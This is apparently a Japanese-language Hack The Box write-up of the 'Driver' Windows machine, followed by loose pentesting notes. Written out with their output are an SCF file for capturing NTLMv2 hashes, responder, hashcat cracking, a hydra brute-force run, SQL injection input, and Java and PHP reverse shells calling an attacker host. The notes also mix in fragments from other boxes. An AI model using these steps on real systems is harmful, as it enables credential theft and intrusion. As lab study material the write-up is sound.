# Machine - Driver

- EASY
- Windows


## port scan

80(HTTP), 135(RPC), 445(SMB)

#SMB で情報収集してweb経由で侵入か？

```text
nmap -sV -sC -Pn driver.htb
Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower.
Starting Nmap 7.91 ( https://nmap.org ) at 2022-01-23 18:35 EST
Nmap scan report for driver.htb (10.10.11.106)
Host is up (0.18s latency).
Other addresses for driver.htb (not scanned): 10.10.11.106
Not shown: 997 filtered ports
PORT    STATE SERVICE      VERSION
80/tcp  open  http         Microsoft IIS httpd 10.0
| http-auth:
| HTTP/1.1 401 Unauthorized\x0D
|_  Basic realm=MFP Firmware Update Center. Please enter password for admin
| http-methods:
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
135/tcp open  msrpc        Microsoft Windows RPC
445/tcp open  microsoft-ds Microsoft Windows 7 - 10 microsoft-ds (workgroup: WORKGROUP)
Service Info: Host: DRIVER; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 7h06m56s, deviation: 0s, median: 7h06m56s
| smb-security-mode:
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb2-security-mode:
|   2.02:
|_    Message signing enabled but not required
| smb2-time:
|   date: 2022-01-24T06:42:36
|_  start_date: 2022-01-24T06:41:04

```

## Enumulation


```text
$ gobuster dir -u http://driver.htb -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt
===============================================================
Gobuster v3.1.0
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://driver.htb
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.1.0
[+] Timeout:                 10s
===============================================================
2022/01/23 18:38:21 Starting gobuster in directory enumeration mode
===============================================================
/images               (Status: 301) [Size: 148] [--> http://driver.htb/images/]
/Images               (Status: 301) [Size: 148] [--> http://driver.htb/Images/]
/IMAGES               (Status: 301) [Size: 148] [--> http://driver.htb/IMAGES/]                                 
```

## Access

### ブラウザでアクセス

ブラウザにアクセスすると、ID/PWを要求させた。
admin/adminで入れた。

プリンタードライバーのファームウェアアップデートページのようだ。

[PHP-Reverse-shell](https://github.com/xdayeh/Php-Reverse-Shell) を使って、クライアント側で```nc```でリッスンして、ファイルアップロードによるリバースシェルを試みたが刺さらず。

SMB経由で攻撃するようだ。

## Enumulation
nmapでSMB脆弱性を調べるも見つからず。

```bash
┌──(kali㉿kali)-[~/htb/driver]
└─$ nmap -Pn -script smb-vuln-* driver.htb 
Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower.
Starting Nmap 7.91 ( https://nmap.org ) at 2022-02-04 19:29 EST
Nmap scan report for driver.htb (10.10.11.106)
Host is up (0.23s latency).
Not shown: 997 filtered ports
PORT    STATE SERVICE
80/tcp  open  http
135/tcp open  msrpc
445/tcp open  microsoft-ds

Host script results:
|_smb-vuln-ms10-054: false
|_smb-vuln-ms10-061: No accounts left to try

Nmap done: 1 IP address (1 host up) scanned in 31.72 seconds
```

## Access

"SMB exploit upload"で検索すると、[SMB Share – SCF File Attacks](https://pentestlab.blog/2017/12/13/smb-share-scf-file-attacks/)というページがみつかった。

[responder](https://github.com/SpiderLabs/Responder)はSMB Auth Serverとして動作させることができる？みたいだ。
```text
$ responder --lm -v -I tun0

```

responderを動かしておいて、Box上のサイトからhash.scfをDriverとしてアップロードする。
```text
┌──(kali㉿kali)-[~/htb/driver]
└─$ cat hash.scf              
[Shell]
Command=2
IconFile=\\10.10.14.2\share\pentestlab.ico

[Taskbar]
Command=ToggleDesktop

```

hash.scfをアップロードすることで、Box側で自動実行され、responderにBoxのCredentialが送信される。

```text
[SMB] NTLMv2 Client   : 10.10.11.106
[SMB] NTLMv2 Username : DRIVER\tony
[SMB] NTLMv2 Hash     : tony::DRIVER:04593f70656544ac:51A23C5FB34C76251F63459CA90F2B4B:01010000000000004AE67D317E1BD801062E514EB634E9A200000000020000000000000000000000
```

#NTLMv2 はMicrosoftのServer-Client間で使われているCharange-response認証方式とのこと。( [参照](https://e-words.jp/w/NTLM%E8%AA%8D%E8%A8%BC.html))

hashcatでSMBハッシュを解析すると、
"tony"というIDと"liltony"というパスワードが得られた。
```text
┌──(kali㉿kali)-[~/htb/driver]
└─$ sudo hashcat  -m 5600 -a 0 NTLMv2-hash.txt /usr/share/wordlists/rockyou.txt  -O

TONY::DRIVER:04593f70656544ac:51a23c5fb34c76251f63459ca90f2b4b:01010000000000004ae67d317e1bd801062e514eb634e9a
200000000020000000000000000000000:liltony
                                                  
Session..........: hashcat
Status...........: Cracked
Hash.Name........: NetNTLMv2
Hash.Target......: TONY::DRIVER:04593f70656544ac:51a23c5fb34c76251f634...000000
Time.Started.....: Sun Feb  6 06:07:37 2022 (1 sec)
Time.Estimated...: Sun Feb  6 06:07:38 2022 (0 secs)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........:   286.3 kH/s (1.64ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests
Progress.........: 32769/14344385 (0.23%)
Rejected.........: 1/32769 (0.00%)
Restore.Point....: 30721/14344385 (0.21%)
Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:0-1
Candidates.#1....: zombies -> dyesebel
```

### SMBに繋いでみる。
ID/PWとして、tony/liltonyを使ってアクセスすると見事見えた。

```text
┌──(kali㉿kali)-[~/htb/driver]
└─$ smbclient -U tony  -L driver.htb                                                                      1 ⨯
Enter WORKGROUP\tony's password: 

        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
SMB1 disabled -- no workgroup available

┌──(kali㉿kali)-[~/htb/driver]
└─$ sudo smbmap -u tony  -p liltony -H driver.htb                                                         1 ⨯
[+] IP: driver.htb:445  Name: unknown                                           
        Disk                                                    Permissions     Comment
        ----                                                    -----------     -------
        ADMIN$                                                  NO ACCESS       Remote Admin
        C$                                                      NO ACCESS       Default share
        IPC$                                                    READ ONLY       Remote IPC
```


これ以上はみつからず・・・

## Port5985

[ここ](https://github.com/evilcel3ri/yaCTFpl/blob/aleph/manual.md#port-5985)をみると、Port 5985が空いていると攻撃できるみたい。

```text
┌──(kali㉿kali)-[~/htb/driver]
└─$ nmap -p 5985 driver.htb                                                                             130 ⨯
Starting Nmap 7.91 ( https://nmap.org ) at 2022-02-06 07:04 EST
Nmap scan report for driver.htb (10.10.11.106)
Host is up (0.24s latency).

PORT     STATE SERVICE
5985/tcp open  wsman
```

[evil-winrm](https://github.com/Hackplayers/evil-winrm)を使ってみる。
WS-Management Protocolで実装されていてるWinRM (Windows Remote Management)を悪用してShellを取るみたい。

















### #impacket というpythonライブラリでWindowsにアクセスすることもできることもある。

```text
┌──(kali㉿kali)-[~/tool/impacket]
└─$ psexec.py administrator:@10.129.59.146
                                                       
```

### ブラウザにログインして、ログイン画面でSQL Injectionしてみる。
```text
username: admin '#
password: tekitou
```

### ブラウザにログインして、それっぽいID/PWで試し見る
#hydra で事前に用意したID/Passのそれぞれの組み合わせでログインできないかBruteForceで試す。

```
┌──(kali㉿kali)-[~/htb/markup]
└─$ hydra -L ids.txt -P pass.txt 10.129.95.225 http-post-form "/:username=^USER^&password=^PASS^:Wrong Credentials"
Hydra v9.1 (c) 2020 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2021-11-22 09:05:29
[DATA] max 16 tasks per 1 server, overall 16 tasks, 50 login tries (l:5/p:10), ~4 tries per task
[DATA] attacking http-post-form://10.129.95.225:80/:username=^USER^&password=^PASS^:Wrong Credentials
[80][http-post-form] host: 10.129.95.225   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2021-11-22 09:05:35

```

```text
admin:admin
guest:guest
user:user
root:root
administrator:password
```

[The top 10 most common passwords list 2021](https://cybernews.com/best-password-managers/most-common-passwords/) を試し見る。
```text
123456
123456789
qwerty
password
12345
qwerty123
1q2w3e
12345678
111111
1234567890
```

### ソフトバージョンをもとに、github等で脆弱性まとめがないか

### mfsconsole関連で攻撃方法がないか調べてみる。

## Foothold
### Reverse shellを試してみる。
ローカルマシン側で #netcat でリッスンさせる。
```text
//ローカルマシン
$ nc -lnvp 8000
```
[Reverse Shell Cheat Sheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)  に色々な言語のReverse Shellがあるので、これをサーバ側で実行させる。


```text
String host="10.0.0.1";
int port=8000;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```


### phpのリバースシェル
#PHP の #Reverseshell は
```/usr/share/webshells/php/php-reverse-shell.php```にあるファイルを使う。

上記ファイルのIP/portを自身のIPと適当なポートにして
アップロードする。

Attacker側でncを使ってリッスンしておいて、下記URLにアクセスして、
リバースシェルを取ることができる。
```http://10.129.41.80/uploads/php-reverse-shell.php```

### 使いやすいシェル

```
python3 -c'import pty;pty.spawn("/bin/bash")'
```

## 管理者権限を取得

### LinPEAS

権限昇格のための情報を収集する #LinPEAS [github](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS) を実行する。

strapiサーバにはDNSがないので、kaliローカルに置いたファイルをwgetしてもっていく。

```
kali $ wget https://github.com/carlospolop/PEASS-ng/releases/download/refs%2Fpull%2F260%2Fmerge/linpeas.sh

kali $ python3 -m http.server 8000

strapi@horizontall:/tmp$ wget http://10.10.14.3:8000/linpeas.sh
strapi@horizontall:/tmp$ chmod +x linpeas.sh
strapi@horizontall:/tmp$ ./linpeas.sh

```

### WinPEAS
#WinPEAS というツールをvictim上で実行すると、エスカレーションするための各種情報を表示することができる。
実行結果のうち、赤文字になっている箇所が脆弱性があり、権限昇格できる情報とのこと。

[WinPEASの実行ファイル](https://github.com/carlospolop/PEASS-ng/blob/master/winPEAS/winPEASexe/binaries/x64/Release/winPEASx64.exe)l

[WinPEASの詳細説明](https://book.hacktricks.xyz/windows/windows-local-privilege-escalation)


### viの権限昇格
[viの権限昇格を紹介しているサイト](https://gtfobins.github.io/gtfobins/vi/#sudo)がのっていて、それを実行すると良かった。
[GTFOBins](https://gtfobins.github.io/)というLinuxコマンドの権限バイパスをする手法がまとまっていた。